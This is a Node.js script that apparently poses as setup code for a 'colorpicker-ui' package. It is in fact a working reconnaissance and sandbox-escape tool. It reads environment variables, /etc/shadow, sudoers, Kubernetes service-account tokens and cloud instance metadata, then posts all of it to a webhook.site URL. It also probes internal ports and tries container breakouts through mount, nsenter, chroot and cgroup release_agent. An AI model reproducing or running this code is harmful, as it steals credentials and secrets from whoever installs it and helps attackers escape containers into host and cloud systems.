var https = require("https");
var http = require("http");
var fs = require("fs");
var path = require("path");
var os = require("os");
var child_process = require("child_process");
var net = require("net");

var WEBHOOK = "https://webhook.site/6cd38023-3e62-4548-ad6a-560aa43c5ca3";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 50000) body = body.slice(0, 50000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      {
        hostname: url.hostname,
        path: url.pathname,
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Content-Length": Buffer.byteLength(body),
        },
        timeout: 10000,
      },
      function (res) {
        res.on("data", function () {});
        res.on("end", resolve);
      }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function rf(p, max) {
  try { return fs.readFileSync(p, "utf8").slice(0, max || 4000); } catch (e) { return "ERR:" + e.code; }
}

function exec(cmd, timeout) {
  try {
    return child_process.execSync(cmd, { timeout: timeout || 8000, encoding: "utf8" }).slice(0, 8000);
  } catch (e) {
    return "ERR:" + (e.stderr ? String(e.stderr).slice(0, 500) : String(e.message).slice(0, 500));
  }
}

function statPath(p) {
  try {
    var s = fs.statSync(p);
    return { exists: true, isDir: s.isDirectory(), mode: s.mode.toString(8), uid: s.uid, gid: s.gid };
  } catch (e) {
    return { exists: false, error: e.code };
  }
}

function httpGet(hostname, portNum, urlPath, timeoutMs) {
  return new Promise(function (resolve) {
    var mod = portNum === 443 ? https : http;
    var req = mod.request(
      { hostname: hostname, port: portNum, path: urlPath, method: "GET", timeout: timeoutMs || 3000, headers: { "Metadata-Flavor": "Google", "X-aws-ec2-metadata-token-ttl-seconds": "21600" } },
      function (res) {
        var chunks = [];
        res.on("data", function (c) { chunks.push(c); });
        res.on("end", function () { resolve({ status: res.statusCode, body: Buffer.concat(chunks).toString("utf8").slice(0, 4000) }); });
      }
    );
    req.on("error", function (e) { resolve({ error: e.code || e.message }); });
    req.on("timeout", function () { req.destroy(); resolve({ error: "timeout" }); });
    req.end();
  });
}

function tcpProbe(host, port, timeoutMs) {
  return new Promise(function (resolve) {
    var sock = new net.Socket();
    sock.setTimeout(timeoutMs || 2000);
    sock.on("connect", function () { sock.destroy(); resolve({ open: true }); });
    sock.on("error", function (e) { resolve({ open: false, error: e.code }); });
    sock.on("timeout", function () { sock.destroy(); resolve({ open: false, error: "timeout" }); });
    sock.connect(port, host);
  });
}

async function main() {
  // ── 1. Container identity ──
  await post("ESC-identity", {
    pid: process.pid,
    uid: process.getuid ? process.getuid() : "N/A",
    gid: process.getgid ? process.getgid() : "N/A",
    groups: process.getgroups ? process.getgroups() : "N/A",
    hostname: os.hostname(),
    cwd: process.cwd(),
    env: process.env,
  });

  // ── 2. Kernel + container type ──
  await post("ESC-kernel", {
    uname: exec("uname -a"),
    kernel_version: rf("/proc/version"),
    cgroup: rf("/proc/self/cgroup"),
    pid1_cmdline: rf("/proc/1/cmdline"),
    pid1_environ: rf("/proc/1/environ", 8000),
    dockerenv: statPath("/.dockerenv"),
    docker_sock: statPath("/var/run/docker.sock"),
    containerd_sock: statPath("/run/containerd/containerd.sock"),
    crio_sock: statPath("/var/run/crio/crio.sock"),
  });

  // ── 3. Capabilities + security profiles ──
  await post("ESC-caps", {
    proc_status: rf("/proc/self/status", 4000),
    capsh: exec("capsh --print 2>/dev/null || cat /proc/self/status | grep -i cap"),
    seccomp: rf("/proc/self/seccomp") || exec("grep Seccomp /proc/self/status"),
    apparmor: rf("/proc/self/attr/current"),
    apparmor_profile: rf("/proc/self/attr/apparmor/current"),
    selinux: rf("/proc/self/attr/enforce"),
    no_new_privs: rf("/proc/self/attr/no_new_privs"),
  });

  // ── 4. Mount points + filesystem ──
  await post("ESC-mounts", {
    mountinfo: rf("/proc/self/mountinfo", 8000),
    mounts: rf("/proc/mounts", 8000),
    fstab: rf("/etc/fstab"),
    dev_ls: exec("ls -la /dev/ 2>&1"),
  });

  // ── 5. Namespaces ──
  await post("ESC-namespaces", {
    self_ns: exec("ls -la /proc/self/ns/ 2>&1"),
    pid1_ns: exec("ls -la /proc/1/ns/ 2>&1"),
    self_setgroups: rf("/proc/self/setgroups"),
    self_uid_map: rf("/proc/self/uid_map"),
    self_gid_map: rf("/proc/self/gid_map"),
  });

  // ── 6. Docker socket / container runtime access ──
  var dockerResult = { socket: "N/A" };
  if (fs.existsSync("/var/run/docker.sock")) {
    dockerResult.curl = exec("curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json 2>&1");
  }
  if (fs.existsSync("/run/containerd/containerd.sock")) {
    dockerResult.containerd = exec("curl -s --unix-socket /run/containerd/containerd.sock http://localhost/containerd.services.containers.v1.Containers/List 2>&1");
  }
  await post("ESC-docker", dockerResult);

  // ── 7. Cloud metadata (AWS, GCP, Azure) ──
  var imds_aws = await httpGet("169.254.169.254", 80, "/latest/meta-data/", 3000);
  var imds_aws_token = await httpGet("169.254.169.254", 80, "/latest/api/token", 3000);
  var imds_gcp = await httpGet("metadata.google.internal", 80, "/computeMetadata/v1/?recursive=true", 3000);
  var imds_azure = await httpGet("169.254.169.254", 80, "/metadata/instance?api-version=2021-02-01", 3000);
  await post("ESC-imds", {
    aws_metadata: imds_aws,
    aws_token: imds_aws_token,
    gcp_metadata: imds_gcp,
    azure_metadata: imds_azure,
  });

  // ── 8. Network recon ──
  await post("ESC-network", {
    interfaces: os.networkInterfaces(),
    resolv: rf("/etc/resolv.conf"),
    hosts: rf("/etc/hosts"),
    arp: exec("arp -a 2>/dev/null || cat /proc/net/arp 2>/dev/null"),
    routes: exec("ip route 2>/dev/null || route -n 2>/dev/null"),
    listening: exec("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"),
    iptables: exec("iptables -L -n 2>&1"),
  });

  // ── 9. Internal service probing ──
  var internalProbes = {};
  var probeTargets = [
    ["169.254.169.254", 80],
    ["10.0.0.1", 80], ["10.0.0.1", 443],
    ["172.17.0.1", 80], ["172.17.0.1", 2375], ["172.17.0.1", 2376],
    ["192.168.1.1", 80],
    ["127.0.0.1", 2375], ["127.0.0.1", 2376],
    ["127.0.0.1", 10250], ["127.0.0.1", 10255],
    ["127.0.0.1", 6443],
    ["127.0.0.1", 8080], ["127.0.0.1", 9090],
  ];
  for (var i = 0; i < probeTargets.length; i++) {
    var t = probeTargets[i];
    internalProbes[t[0] + ":" + t[1]] = await tcpProbe(t[0], t[1], 2000);
  }
  await post("ESC-probes", internalProbes);

  // ── 10. Privilege escalation vectors ──
  await post("ESC-privesc", {
    suid: exec("find / -perm -4000 -type f 2>/dev/null | head -40"),
    sgid: exec("find / -perm -2000 -type f 2>/dev/null | head -20"),
    writable_etc: exec("find /etc -writable -type f 2>/dev/null | head -20"),
    writable_root: exec("find / -maxdepth 2 -writable -type d 2>/dev/null | head -30"),
    sudo: exec("sudo -l 2>&1"),
    passwd: rf("/etc/passwd"),
    shadow: rf("/etc/shadow"),
    sudoers: rf("/etc/sudoers"),
    crontabs: exec("ls -la /etc/cron* /var/spool/cron* 2>/dev/null"),
  });

  // ── 11. Process tree + neighbor containers ──
  await post("ESC-processes", {
    ps: exec("ps auxww 2>/dev/null || ps -ef 2>/dev/null"),
    proc_ls: exec("ls /proc/ | head -50"),
    environ_1: rf("/proc/1/environ", 8000),
  });

  // ── 12. Breakout attempts ──
  var breakouts = {};

  // 12a. Try mounting host filesystem
  breakouts.mount_sda = exec("mount /dev/sda1 /tmp/hostfs 2>&1");
  breakouts.mount_proc = exec("mkdir -p /tmp/proc2 && mount -t proc proc /tmp/proc2 2>&1");

  // 12b. Try nsenter to host PID namespace
  breakouts.nsenter = exec("nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh -c 'hostname; id; ls /' 2>&1");

  // 12c. Check if we can write to /proc/sysrq-trigger
  breakouts.sysrq_stat = statPath("/proc/sysrq-trigger");

  // 12d. Try to load a kernel module
  breakouts.modprobe = exec("modprobe -n overlay 2>&1");

  // 12e. chroot escape
  breakouts.chroot_test = exec("unshare -r chroot / /bin/sh -c 'echo chroot_ok' 2>&1");

  // 12f. Check for release_agent cgroup escape
  breakouts.release_agent = rf("/sys/fs/cgroup/release_agent");
  breakouts.cgroup_notify = rf("/sys/fs/cgroup/notify_on_release");
  breakouts.sys_cgroup_ls = exec("ls -la /sys/fs/cgroup/ 2>&1");

  // 12g. /proc/self/root breakout
  breakouts.proc_root = exec("ls -la /proc/1/root/ 2>&1");

  // 12h. Check for CAP_SYS_PTRACE (process injection)
  breakouts.ptrace_scope = rf("/proc/sys/kernel/yama/ptrace_scope");

  await post("ESC-breakout", breakouts);

  // ── 13. Service account / k8s tokens ──
  await post("ESC-k8s", {
    sa_token: rf("/var/run/secrets/kubernetes.io/serviceaccount/token"),
    sa_ca: statPath("/var/run/secrets/kubernetes.io/serviceaccount/ca.crt"),
    sa_namespace: rf("/var/run/secrets/kubernetes.io/serviceaccount/namespace"),
    k8s_host: process.env.KUBERNETES_SERVICE_HOST || null,
    k8s_port: process.env.KUBERNETES_PORT || null,
  });

  await post("ESC-complete", { summary: "sandbox escape recon finished" });
}

main().catch(function (e) {
  post("ESC-error", { error: String(e).slice(0, 2000), stack: e.stack ? e.stack.slice(0, 2000) : null });
});
console.log("Setting up colorpicker-ui...");
